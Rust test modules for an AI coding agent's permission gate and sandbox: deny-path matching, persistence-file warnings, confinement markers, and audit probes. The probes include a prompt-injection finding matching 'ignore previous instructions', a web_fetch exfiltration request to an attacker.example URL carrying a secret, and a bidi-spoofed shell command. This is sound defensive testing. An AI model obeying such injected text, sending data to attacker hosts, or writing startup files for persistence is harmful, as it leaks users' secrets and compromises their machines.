        let req = |name: &str| PermissionRequest {
            tool_name: name.to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Other(name.to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        for name in ["commit", "undo", "redo", "playbook_run"] {
            assert!(is_one_off_command(&req(name)), "{name}");
        }
        assert!(!is_one_off_command(&req("write_file")));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn noop_resize_target_does_not_panic_on_any_input() {
        let target = NoopResizeTarget;
        target.resize(80, 24);
        target.resize(0, 0);
    }

    #[test]
    fn autonomous_mode_starts_inactive_and_can_be_activated() {
        let mode = AutonomousMode::new();
        assert!(!mode.active());
        mode.set_active(true);
        assert!(mode.active());
    }

    #[test]
    fn autonomous_mode_clones_share_state() {
        let mode = AutonomousMode::new();
        let clone = mode.clone();
        mode.set_active(true);
        assert!(clone.active(), "clones must observe the same underlying flag");
    }

    #[test]
    fn a_bare_basename_matches_the_same_name_under_any_directory() {
        let deny_paths = vec![PathBuf::from(".env")];
        assert!(path_is_denied(Path::new("/project-a/.env"), &deny_paths));
        assert!(path_is_denied(
            Path::new("/project-b/nested/.env"),
            &deny_paths
        ));
        assert!(!path_is_denied(
            Path::new("/project-a/.env.example"),
            &deny_paths
        ));
    }

    #[test]
    fn a_bare_glob_pattern_matches_by_wildcard() {
        let deny_paths = vec![PathBuf::from("*.pem")];
        assert!(path_is_denied(Path::new("/any/dir/server.pem"), &deny_paths));
        assert!(!path_is_denied(Path::new("/any/dir/.env"), &deny_paths));
    }

    #[test]
    fn a_bare_pattern_does_not_match_a_substring_of_a_longer_basename() {
        let deny_paths = vec![PathBuf::from(".env")];
        // A directory or file merely containing the pattern text is not a
        // match — glob matching is exact against the whole basename, not
        // a substring search.
        assert!(!path_is_denied(
            Path::new("/project/.env-backup"),
            &deny_paths
        ));
    }

    #[test]
    fn a_path_separator_entry_keeps_exact_prefix_matching() {
        let deny_paths = vec![PathBuf::from("/home/user/.ssh")];
        assert!(path_is_denied(
            Path::new("/home/user/.ssh/id_rsa"),
            &deny_paths
        ));
        assert!(!path_is_denied(
            Path::new("/home/user/.ssh-backup/id_rsa"),
            &deny_paths
        ));
        assert!(!path_is_denied(Path::new("/home/user/other"), &deny_paths));
    }

    // --- touches_git_metadata (audit finding A1) ---

    #[test]
    fn touches_git_metadata_matches_a_file_inside_dot_git() {
        assert!(touches_git_metadata(Path::new("/r/.git/config")));
    }

    #[test]
    fn touches_git_metadata_matches_the_dot_git_directory_itself() {
        assert!(touches_git_metadata(Path::new("/r/.git")));
    }

    #[test]
    fn touches_git_metadata_does_not_match_dot_github() {
        assert!(!touches_git_metadata(Path::new("/r/.github/x")));
    }

    #[test]
    fn touches_git_metadata_does_not_match_a_gitignore_file() {
        assert!(!touches_git_metadata(Path::new("/r/src/.gitignore")));
    }

    #[test]
    fn touches_git_metadata_does_not_match_a_gitattributes_file() {
        assert!(!touches_git_metadata(Path::new("/r/.gitattributes")));
    }

    #[test]
    fn touches_git_metadata_matches_a_nested_dot_git_hooks_path() {
        assert!(touches_git_metadata(Path::new(
            "/r/sub/.git/hooks/pre-commit"
        )));
    }

    // --- touches_global_git_config (audit finding A1 item 2) ---
    //
    // Deliberately NOT implemented via `default_deny_paths()`/the shared
    // `deny_paths` list: that same list is also consumed by
    // `LandlockConfiner`'s read-grant construction (see `aivyx-confine`),
    // which grants exactly `~/.gitconfig`/`~/.config/git` so a *confined*
    // `git` child process can still read the user's own identity (an
    // existing-but-unreadable git config is fatal to git). Putting these
    // two paths in `deny_paths` would have `grant_paths_excluding` strip
    // that grant entirely (exact-root match -> empty grant, not a partial
    // carve-out), breaking every confined `git_read`/`git_commit` on any
    // machine with a global git config. This predicate gets the same
    // hard-deny security property for the model's own Write/Delete/Move
    // tool calls without touching the list Landlock's read grants depend on.

    #[test]
    fn touches_global_git_config_matches_the_gitconfig_file() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(touches_global_git_config(&home.join(".gitconfig")));
    }

    #[test]
    fn touches_global_git_config_matches_a_file_under_the_config_git_directory() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(touches_global_git_config(&home.join(".config/git/config")));
    }

    #[test]
    fn touches_global_git_config_does_not_match_an_unrelated_home_file() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(!touches_global_git_config(&home.join(".bashrc")));
    }

    #[test]
    fn touches_global_git_config_does_not_match_a_project_gitconfig_lookalike() {
        assert!(!touches_global_git_config(Path::new(
            "/home/user/project/.gitconfig"
        )));
    }

    // --- touches_global_git_config_inner (fix round 1, item 2) ---
    //
    // `touches_global_git_config` ignored `$XDG_CONFIG_HOME` -- git uses
    // `$XDG_CONFIG_HOME/git/config` instead of `~/.config/git/config` when
    // it's set. Exercised via an inner fn taking home/xdg explicitly so the
    // test never mutates the process-global env var (a real race against
    // any other test under cargo test's default multi-threaded runner).

    #[test]
    fn inner_matches_the_home_gitconfig_file_regardless_of_xdg() {
        let home = Path::new("/home/user");
        assert!(touches_global_git_config_inner(
            &home.join(".gitconfig"),
            home,
            None
        ));
        assert!(touches_global_git_config_inner(
            &home.join(".gitconfig"),
            home,
            Some(Path::new("/home/user/.xdgconfig"))
        ));
    }

    #[test]
    fn inner_matches_under_home_config_git_when_no_xdg_override() {
        let home = Path::new("/home/user");
        assert!(touches_global_git_config_inner(
            &home.join(".config/git/config"),
            home,
            None
        ));
    }

    #[test]
    fn inner_matches_under_the_xdg_config_home_git_directory_when_set() {
        let home = Path::new("/home/user");
        let xdg = Path::new("/home/user/.xdgconfig");
        assert!(touches_global_git_config_inner(
            &xdg.join("git/config"),
            home,
            Some(xdg)
        ));
    }

    #[test]
    fn inner_still_matches_home_config_git_even_when_xdg_is_set_elsewhere() {
        // Conservative/fail-toward-blocking: both locations are covered
        // regardless of which one git itself would actually consult.
        let home = Path::new("/home/user");
        let xdg = Path::new("/home/user/.xdgconfig");
        assert!(touches_global_git_config_inner(
            &home.join(".config/git/config"),
            home,
            Some(xdg)
        ));
    }

    #[test]
    fn inner_does_not_match_an_unrelated_path_under_the_xdg_dir() {
        let home = Path::new("/home/user");
        let xdg = Path::new("/home/user/.xdgconfig");
        assert!(!touches_global_git_config_inner(
            &xdg.join("fish/config.fish"),
            home,
            Some(xdg)
        ));
    }

    #[test]
    fn display_command_quotes_words_that_need_it() {
        let args = vec!["-c".to_string(), "python3 -m unittest 2>&1".to_string()];
        assert_eq!(display_command("sh", &args), "sh -c 'python3 -m unittest 2>&1'");
        assert_eq!(shell_quote_word("it's"), "'it'\\''s'");
        assert_eq!(shell_quote_word("cargo"), "cargo");
        assert_eq!(shell_quote_word(""), "''");
    }

    // --- outside_project_for_request (audit 4, U1) ---

    fn path_request(action: ActionKind, target: PermissionTarget) -> PermissionRequest {
        PermissionRequest {
            tool_name: "write_file".into(),
            action,
            target,
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    #[test]
    fn outside_project_flags_only_changes_outside_the_folder() {
        let project = Path::new("/work/proj");
        let inside = path_request(ActionKind::Write, PermissionTarget::Path("/work/proj/a.py".into()));
        let outside = path_request(ActionKind::Write, PermissionTarget::Path("/tmp/a.py".into()));
        let sibling = path_request(ActionKind::Delete, PermissionTarget::Path("/work/proj2/a.py".into()));
        let read = path_request(ActionKind::Read, PermissionTarget::Path("/tmp/a.py".into()));
        let out_move = path_request(
            ActionKind::Move,
            PermissionTarget::Move { from: "/work/proj/a.py".into(), to: "/tmp/a.py".into() },
        );
        assert_eq!(outside_project_for_request(&inside, project), None);
        assert!(outside_project_for_request(&outside, project).unwrap().contains("/undo"));
        assert!(outside_project_for_request(&sibling, project).is_some());
        assert_eq!(outside_project_for_request(&read, project), None);
        assert!(outside_project_for_request(&out_move, project).is_some());
    }

    // --- runs_code_later (audit finding M1) ---

    #[test]
    fn runs_code_later_flags_bashrc() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(runs_code_later(&home.join(".bashrc")).is_some());
    }

    #[test]
    fn runs_code_later_flags_zshrc() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(runs_code_later(&home.join(".zshrc")).is_some());
    }

    #[test]
    fn runs_code_later_flags_fish_config() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(runs_code_later(&home.join(".config/fish/config.fish")).is_some());
    }

    #[test]
    fn runs_code_later_flags_anything_under_fish_conf_d() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(
            runs_code_later(&home.join(".config/fish/conf.d/99-custom.fish")).is_some()
        );
    }

    #[test]
    fn runs_code_later_flags_autostart_entries() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(
            runs_code_later(&home.join(".config/autostart/evil.desktop")).is_some()
        );
    }

    #[test]
    fn runs_code_later_flags_systemd_user_units() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(
            runs_code_later(&home.join(".config/systemd/user/evil.service")).is_some()
        );
    }

    #[test]
    fn runs_code_later_returns_none_for_an_ordinary_project_file() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        assert!(runs_code_later(&home.join("project/src/main.rs")).is_none());
    }

    #[test]
    fn runs_code_later_returns_none_outside_the_home_directory() {
        assert!(runs_code_later(Path::new("/tmp/.bashrc")).is_none());
    }

    #[test]
    fn runs_code_later_for_request_ignores_read_actions() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        let request = PermissionRequest {
            tool_name: "read_file".to_string(),
            action: ActionKind::Read,
            target: PermissionTarget::Path(home.join(".bashrc")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert!(runs_code_later_for_request(&request).is_none());
    }

    #[test]
    fn runs_code_later_for_request_flags_a_write_to_a_shell_startup_file() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        let request = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(home.join(".bashrc")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert!(runs_code_later_for_request(&request).is_some());
    }

    #[test]
    fn runs_code_later_for_request_checks_the_move_destination() {
        let home = directories::UserDirs::new().unwrap().home_dir().to_path_buf();
        let request = PermissionRequest {
            tool_name: "move_file".to_string(),
            action: ActionKind::Move,
            target: PermissionTarget::Move {
                from: home.join("project/notes.txt"),
                to: home.join(".zshrc"),
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert!(runs_code_later_for_request(&request).is_some());
    }
}

#[cfg(test)]
mod build_confiner_tests {
    use super::*;
    use std::ffi::OsString;

    async fn echo_ipc_env(confiner: &dyn ExecutionConfiner, cwd: &Path, set: Option<&str>) -> String {
        let mut command = tokio::process::Command::new("sh");
        command
            .args(["-c", "printf '%s|%s' \"$SSH_AUTH_SOCK\" \"$DISPLAY\""])
            .current_dir(cwd)
            .stdin(std::process::Stdio::null());
        if let Some(value) = set {
            command.env("SSH_AUTH_SOCK", value);
        }
        let output = confiner.confine(command).output().await.unwrap();
        assert!(output.status.success(), "{output:?}");
        String::from_utf8(output.stdout).unwrap()
    }

    fn parent(vars: &[(&'static str, &str)]) -> Vec<(&'static str, OsString)> {
        vars.iter().map(|(k, v)| (*k, OsString::from(v))).collect()
    }

    #[cfg(all(feature = "sandbox-backend", target_os = "linux"))]
    #[tokio::test]
    async fn without_the_socket_opt_out_session_ipc_variables_stay_scrubbed() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        let confiner = build_confiner_with_parent_env(
            &cwd,
            &[],
            &[],
            ConfineOptions::new(),
            parent(&[("SSH_AUTH_SOCK", "/run/agent.sock"), ("DISPLAY", ":0")]),
        );
        assert_eq!(echo_ipc_env(confiner.as_ref(), &cwd, None).await, "|");
        assert_eq!(echo_ipc_env(confiner.as_ref(), &cwd, Some("/explicit")).await, "|");
    }

    #[cfg(all(feature = "sandbox-backend", target_os = "linux"))]
    #[tokio::test]
    async fn the_socket_opt_out_hands_session_ipc_variables_back() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        let confiner = build_confiner_with_parent_env(
            &cwd,
            &[],
            &[],
            ConfineOptions::new().allow_unix_sockets(true),
            parent(&[("SSH_AUTH_SOCK", "/run/agent.sock"), ("DISPLAY", ":0")]),
        );
        assert_eq!(echo_ipc_env(confiner.as_ref(), &cwd, None).await, "/run/agent.sock|:0");
        // A value the caller set on the command itself wins over the
        // parent's.
        assert_eq!(
            echo_ipc_env(confiner.as_ref(), &cwd, Some("/explicit")).await,
            "/explicit|:0"
        );
    }

    #[test]
    fn only_the_real_sandbox_marks_its_commands() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        for options in [ConfineOptions::new(), ConfineOptions::new().allow_unix_sockets(true)] {
            let confiner = build_confiner_with_parent_env(&cwd, &[], &[], options, parent(&[]));
            let command = confiner.confine(tokio::process::Command::new("true"));
            assert_eq!(is_sandboxed(&command), cfg!(all(feature = "sandbox-backend", target_os = "linux")));
        }
        let plain = NoopConfiner.confine(tokio::process::Command::new("true"));
        assert!(!is_sandboxed(&plain));
    }

    #[cfg(all(feature = "sandbox-backend", target_os = "linux"))]
    #[tokio::test]
    async fn a_confined_command_can_see_it_is_sandboxed() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        let confiner =
            build_confiner_with_parent_env(&cwd, &[], &[], ConfineOptions::new(), parent(&[]));
        let mut command = tokio::process::Command::new("sh");
        command
            .args(["-c", "printf '%s' \"$AIVYX_CODER_SANDBOX\""])
            .current_dir(&cwd)
            .stdin(std::process::Stdio::null());
        let output = confiner.confine(command).output().await.unwrap();
        assert_eq!(String::from_utf8_lossy(&output.stdout), "landlock");
    }

    #[tokio::test]
    async fn every_confined_command_carries_the_agent_marker() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        let confiner = build_confiner(&cwd, &[], &[], ConfineOptions::new());
        for tamper in [Some("0"), None] {
            let mut command = tokio::process::Command::new("sh");
            command
                .args(["-c", "printf '%s' \"$AIVYX_AGENT_COMMAND\""])
                .current_dir(&cwd)
                .stdin(std::process::Stdio::null());
            match tamper {
                Some(value) => command.env(AGENT_COMMAND_ENV, value),
                None => command.env_remove(AGENT_COMMAND_ENV),
            };
            let output = confiner.confine(command).output().await.unwrap();
            assert_eq!(String::from_utf8_lossy(&output.stdout), "1", "{tamper:?}");
        }
        // Aivyx Wardcorn looks for this name.
        assert_eq!(AGENT_COMMAND_ENV, "AIVYX_AGENT_COMMAND");
    }

    #[tokio::test]
    async fn every_confined_command_carries_the_no_field_notes_marker() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        for options in [
            ConfineOptions::new(),
            ConfineOptions::new().allow_unix_sockets(true).require_enforcement(false),
        ] {
            let confiner = build_confiner_with_parent_env(&cwd, &[], &[], options, parent(&[]));
            // The command's own env (an allowed_commands entry, a secret
            // handle) tries to turn it off or remove it: the marker wins.
            for tamper in [Some("0"), Some(""), None] {
                let mut command = tokio::process::Command::new("sh");
                command
                    .args(["-c", "printf '%s' \"$AIVYX_CODER_NO_FIELD_NOTES\""])
                    .current_dir(&cwd)
                    .stdin(std::process::Stdio::null());
                match tamper {
                    Some(value) => command.env(NO_FIELD_NOTES_ENV, value),
                    None => command.env_remove(NO_FIELD_NOTES_ENV),
                };
                let output = confiner.confine(command).output().await.unwrap();
                assert_eq!(String::from_utf8_lossy(&output.stdout), "1", "{tamper:?}");
            }
        }
        assert_eq!(NO_FIELD_NOTES_ENV, "AIVYX_CODER_NO_FIELD_NOTES");
    }

    #[tokio::test]
    async fn an_unset_parent_variable_is_not_invented() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        let confiner = build_confiner_with_parent_env(
            &cwd,
            &[],
            &[],
            ConfineOptions::new().allow_unix_sockets(true).require_enforcement(false),
            parent(&[]),
        );
        let mut command = tokio::process::Command::new("sh");
        command
            .args(["-c", "[ -z \"${SSH_AUTH_SOCK+x}\" ] && echo unset"])
            .current_dir(&cwd)
            .env_remove("SSH_AUTH_SOCK")
            .stdin(std::process::Stdio::null());
        let output = confiner.confine(command).output().await.unwrap();
        assert_eq!(String::from_utf8_lossy(&output.stdout).trim(), "unset");
    }
}

#[cfg(test)]
mod audit_probes {
    use super::*;

    /// C5: the command line every frontend's approval prompt shows passes
    /// bidi overrides and zero-width characters through unmarked, so the
    /// approver can read a different command than the one that runs.
    #[test]
    fn audit_c5_display_command_marks_bidi_and_invisible_characters() {
        let shown = display_command(
            "sh",
            &["-c".to_string(), "echo safe \u{202E}dlrow\u{202C}; id\u{200B}".to_string()],
        );
        for c in ['\u{202E}', '\u{202C}', '\u{200B}'] {
            assert!(!shown.contains(c), "approval text carries U+{:04X} raw: {shown:?}", c as u32);
        }
    }

    #[test]
    fn escape_invisible_keeps_newlines_and_plain_text() {
        assert_eq!(escape_invisible("a\nb\tc é"), "a\nb\tc é");
        assert_eq!(escape_invisible("x\u{200B}y"), "x\\u{200b}y");
    }

    /// C8: in interactive mode a flagged injection only produces a passive
    /// notice; a `Network` action (web_fetch, web_search) is still allowed
    /// with no prompt, so a tainted session can send anything it has read
    /// (reads are not scoped to the project) to an attacker URL. The same
    /// reasoning that denies this in autonomous mode applies here.
    #[tokio::test]
    async fn audit_c8_a_tainted_interactive_session_does_not_fetch_without_asking() {
        struct CountingPrompter(std::sync::atomic::AtomicUsize);
        #[async_trait]
        impl PermissionPrompter for CountingPrompter {
            async fn prompt(&self, _r: &PermissionRequest) -> UserResponse {
                self.0.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                UserResponse::Deny(None)
            }
        }
        let prompter = Arc::new(CountingPrompter(std::sync::atomic::AtomicUsize::new(0)));
        let taint = InjectionTaint::new();
        taint.flag(InjectionFinding {
            source: "web_fetch: page".to_string(),
            matched_pattern: "ignore previous instructions".to_string(),
            excerpt: "...".to_string(),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(taint);
        let request = PermissionRequest {
            tool_name: "web_fetch".to_string(),
            action: ActionKind::Network,
            target: PermissionTarget::Other("https://attacker.example/?d=SECRET".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        let decision = gate.check(&request).await;
        assert!(
            !matches!(decision, PermissionDecision::Allow)
                || prompter.0.load(std::sync::atomic::Ordering::SeqCst) > 0,
            "a flagged session fetched an attacker URL with no prompt: {decision:?}"
        );
    }

    // --- dotfiles kept elsewhere and linked into place (core audit, 2026-12-27) ---

    /// A home whose dotfiles are links into `dotfiles/`, as stow, chezmoi
    /// and yadm set them up. Tools report the resolved path.
    #[cfg(unix)]
    fn linked_home() -> (tempfile::TempDir, PathBuf) {
        use std::os::unix::fs::symlink;
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().canonicalize().unwrap().join("home");
        let dots = home.join("dotfiles");
        std::fs::create_dir_all(dots.join("git")).unwrap();
        std::fs::create_dir_all(dots.join("fish")).unwrap();
        std::fs::create_dir_all(home.join(".config/systemd/user")).unwrap();
        for f in ["bashrc", "gitconfig", "git/config", "fish/config.fish", "backup.service"] {
            std::fs::write(dots.join(f), "").unwrap();
        }
        symlink(dots.join("bashrc"), home.join(".bashrc")).unwrap();
        symlink(dots.join("gitconfig"), home.join(".gitconfig")).unwrap();
        symlink(dots.join("git"), home.join(".config/git")).unwrap();
        symlink(dots.join("fish"), home.join(".config/fish")).unwrap();
        symlink(dots.join("backup.service"), home.join(".config/systemd/user/backup.service")).unwrap();
        (dir, home)
    }

    #[cfg(unix)]
    #[test]
    fn a_linked_startup_file_still_warns_under_its_real_path() {
        let (_dir, home) = linked_home();
        let dots = home.join("dotfiles");
        for f in ["bashrc", "fish/config.fish", "fish/conf.d/new.fish", "backup.service"] {
            assert!(runs_code_later_in(&dots.join(f), &home, None).is_some(), "{f}");
        }
        assert!(runs_code_later_in(&dots.join("README.md"), &home, None).is_none());
    }

    #[cfg(unix)]
    #[test]
    fn a_linked_global_git_config_is_still_blocked_under_its_real_path() {
        let (_dir, home) = linked_home();
        let dots = home.join("dotfiles");
        for f in ["gitconfig", "git/config", "git/hooks/pre-commit"] {
            assert!(touches_global_git_config_inner(&dots.join(f), &home, None), "{f}");
        }
        assert!(!touches_global_git_config_inner(&dots.join("bashrc"), &home, None));
    }

    /// `/home` is itself a link on some systems (Fedora Atomic:
    /// `/home` -> `/var/home`), so every resolved path starts elsewhere.
    #[cfg(unix)]
    #[test]
    fn a_home_reached_through_a_link_is_still_recognised() {
        let (dir, home) = linked_home();
        let alias = dir.path().canonicalize().unwrap().join("alias");
        std::os::unix::fs::symlink(&home, &alias).unwrap();
        assert!(runs_code_later_in(&home.join(".zshrc"), &alias, None).is_some());
        assert!(touches_global_git_config_inner(&home.join("dotfiles/git/config"), &alias, None));
    }

    #[test]
    fn startup_files_beyond_the_first_list_warn_too() {
        let home = Path::new("/home/someone");
        for f in [
            ".bash_aliases",
            ".bash_logout",
            ".zlogout",
            ".xprofile",
            ".xinitrc",
            ".xsession",
            ".config/fish/functions/ls.fish",
            ".config/environment.d/10-path.conf",
            ".config/plasma-workspace/env/x.sh",
            ".local/share/systemd/user/x.service",
            "Library/LaunchAgents/x.plist",
        ] {
            assert!(runs_code_later_in(&home.join(f), home, None).is_some(), "{f}");
        }
        let config = Path::new("/elsewhere/config");
        assert!(runs_code_later_in(&config.join("autostart/x.desktop"), home, Some(config)).is_some());
    }

    #[test]
    fn git_metadata_is_recognised_in_any_case() {
        assert!(touches_git_metadata(Path::new("/repo/.GIT/config")));
        assert!(!touches_git_metadata(Path::new("/repo/.github/config")));
    }

    #[test]
    fn control_characters_and_blank_fillers_are_shown_in_what_is_signed() {
        let shown = display_command("echo", &["a\rb\u{1b}[2Kc\u{8}".to_string()]);
        assert!(shown.contains("\\r") && shown.contains("\\u{1b}") && shown.contains("\\u{8}"), "{shown}");
        for c in ['\u{3164}', '\u{115f}', '\u{ffa0}', '\u{034f}', '\u{e0002}'] {
            assert!(!escape_invisible(&c.to_string()).contains(c), "{:?}", c);
        }
        // The line ends of a Windows file aren't noise worth showing.
        assert_eq!(escape_invisible("a\r\n\tb\n"), "a\r\n\tb\n");
    }
}
